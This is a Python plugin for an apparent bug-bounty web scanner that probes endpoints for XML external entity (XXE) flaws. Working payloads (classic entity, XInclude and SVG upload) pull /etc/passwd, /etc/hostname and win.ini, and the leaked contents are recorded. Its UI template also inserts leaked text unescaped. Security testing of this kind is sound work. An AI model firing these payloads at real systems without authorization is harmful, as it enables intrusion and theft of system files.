from __future__ import annotations

import asyncio
import re
import uuid
import hashlib
from typing import Dict, List, Optional, Tuple

import aiohttp

from core.bugbounty.web.scanner.steps.deep import register_step
from core.bugbounty.web.scanner.plugin_registry import PLUGIN_REGISTRY

_SAFE_HEADERS = {"User-Agent": "Mozilla/5.0", "Accept-Encoding": "gzip, deflate"}

PLUGIN_REGISTRY.register_ui_tab(
    id="xxe_deep",
    name="XXE",
    icon="⊗",
    color="red",
    render_js=r'''
const sev = (it.severity || 'info').toLowerCase();
const sevCls = sev === 'critical' || sev === 'high' ? 'sev-critical-b sev-high-b' : 'sev-medium-b';
const typeColors = { inband:'#ef4444', blind_oob:'#f59e0b', xinclude:'#a78bfa', svg_xxe:'#ec4899', soap:'#06b6d4', error_based:'#f97316' };
const dot = typeColors[it.xxe_type] || '#ef4444';
return `<div class="finding-card" style="border-left:3px solid ${dot};margin-bottom:0.65rem;">
  <div style="display:flex;justify-content:space-between;align-items:flex-start;gap:0.5rem;margin-bottom:0.35rem;">
    <div style="display:flex;align-items:center;gap:0.5rem;">
      <span style="width:8px;height:8px;border-radius:50%;background:${dot};flex-shrink:0;display:inline-block;"></span>
      <span style="font-weight:800;font-size:0.82rem;color:white;">XXE — ${(it.xxe_type||'').replace(/_/g,' ').toUpperCase()}</span>
    </div>
    <span class="sev-badge ${sevCls}">${sev.toUpperCase()}</span>
  </div>
  <div style="font-family:'Space Mono',monospace;font-size:0.63rem;color:rgba(255,255,255,0.45);margin-bottom:0.3rem;">${it.url || ''}</div>
  <div class="finding-desc" style="font-size:0.72rem;">${it.detail || ''}</div>
  ${it.leaked_content ? `<div style="margin-top:0.41rem;background:rgba(239,68,68,0.08);border:1px solid rgba(239,68,68,0.15);border-radius:6px;padding:0.45rem;font-family:'Space Mono',monospace;font-size:0.6rem;color:#fca5a5;word-break:break-all;">${it.leaked_content}</div>` : ''}
</div>`;
''',
)

FILE_TARGETS = [
    ("file:///etc/passwd", re.compile(r"root:.*:/bin/|nobody:.*:/|www-data:.*:/"), "/etc/passwd"),
    ("file:///etc/hostname", re.compile(r"^[a-z][a-z0-9\-\.]{1,50}$", re.M), "/etc/hostname"),
    ("file:///windows/win.ini", re.compile(r"\[fonts\]|\[extensions\]", re.I), "win.ini"),
]

def _classic_xxe(uri: str, tag: str = "root") -> str:
    return f'<?xml version="1.0"?><!DOCTYPE {tag} [<!ENTITY xxe SYSTEM "{uri}">]><{tag}>&xxe;</{tag}>'

def _xinclude_xxe(path: str = "/etc/passwd") -> str:
    return f'<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="{path}"/></foo>'

def _svg_xxe(uri: str) -> bytes:
    return (f'<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "{uri}">]>'
            f'<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>').encode()

async def _post_xml(session: aiohttp.ClientSession, url: str, body: str, content_type: str = "application/xml") -> Tuple[int, str]:
    try:
        async with session.post(url, data=body.encode(), headers=dict(_SAFE_HEADERS, **{"Content-Type": content_type}), timeout=15, ssl=False) as r:
            return r.status, await r.text(errors="replace")
    except Exception: return 0, ""

def _extract_leaked(body: str, rx: re.Pattern) -> str:
    m = rx.search(body)
    if m:
        s, e = max(0, m.start()-20), min(len(body), m.end()+80)
        return body[s:e].strip()
    return ""

async def _probe_inband(session: aiohttp.ClientSession, url: str) -> Optional[Dict]:
    for uri, rx, label in FILE_TARGETS:
        status, body = await _post_xml(session, url, _classic_xxe(uri))
        if rx.search(body):
            # Confirm
            _, c_body = await _post_xml(session, url, _classic_xxe("file:///etc/hostname", "c"))
            if rx.search(body) or re.search(r"^[a-z][a-z0-9\-\.]{1,50}$", c_body, re.M):
                return {
                    "xxe_type": "inband", "severity": "critical", "url": url,
                    "detail": f"In-band XXE: {label} leaked in response.",
                    "leaked_content": _extract_leaked(body, rx)[:350],
                }
    return None

async def _probe_svg(session: aiohttp.ClientSession, url: str) -> Optional[Dict]:
    if not re.search(r'/upload|/import|/avatar|/image', url, re.I): return None
    for uri, rx, label in FILE_TARGETS[:2]:
        try:
            form = aiohttp.FormData()
            form.add_field("file", _svg_xxe(uri), filename="t.svg", content_type="image/svg+xml")
            async with session.post(url, data=form, headers=_SAFE_HEADERS, timeout=15, ssl=False) as r:
                body = await r.text(errors="replace")
                if rx.search(body):
                    return {
                        "xxe_type": "svg_xxe", "severity": "critical", "url": url,
                        "detail": f"SVG XXE: {label} leaked via upload.",
                        "leaked_content": _extract_leaked(body, rx)[:350],
                    }
        except Exception: continue
    return None

@register_step("xxe_deep")
async def step_xxe_deep(ctx, batch: List[str], tm) -> None:
    http_eps = [u for u in batch if u.startswith("http")]
    xml_eps = [u for u in http_eps if re.search(r'\.xml$|/xml|/soap|/wsdl|/api|/import|/upload', u, re.I)]
    if not xml_eps: return

    tm.append_log(ctx.target_id, f"[xxe] Probing {len(xml_eps)} endpoints")
    connector = aiohttp.TCPConnector(ssl=False, limit=8)
    async with aiohttp.ClientSession(connector=connector, headers=_SAFE_HEADERS) as session:
        all_findings = []
        sem = asyncio.Semaphore(4)
        seen = set()

        async def _run(u):
            if u in seen: return
            seen.add(u)
            async with sem:
                f1 = await _probe_inband(session, u)
                f2 = await _probe_svg(session, u)
                if f1: all_findings.append(f1)
                if f2: all_findings.append(f2)
                # XInclude
                _, xb = await _post_xml(session, u, _xinclude_xxe())
                if re.search(r"root:.*:/bin/", xb):
                    all_findings.append({"xxe_type": "xinclude", "severity": "critical", "url": u, "detail": "XInclude XXE: /etc/passwd leaked."})

        await asyncio.gather(*(_run(u) for u in xml_eps[:30]), return_exceptions=True)

        if all_findings:
            tm.add_plugin_data(ctx.target_id, "xxe_deep", all_findings)
            for f in all_findings:
                tm.add_finding(ctx.target_id, f["severity"], f"XXE ({f['xxe_type'].replace('_',' ').title()})", f"{f['url']} — {f['detail']}")
    
    tm.append_log(ctx.target_id, f"[xxe] Done — {len(all_findings)} finding(s)")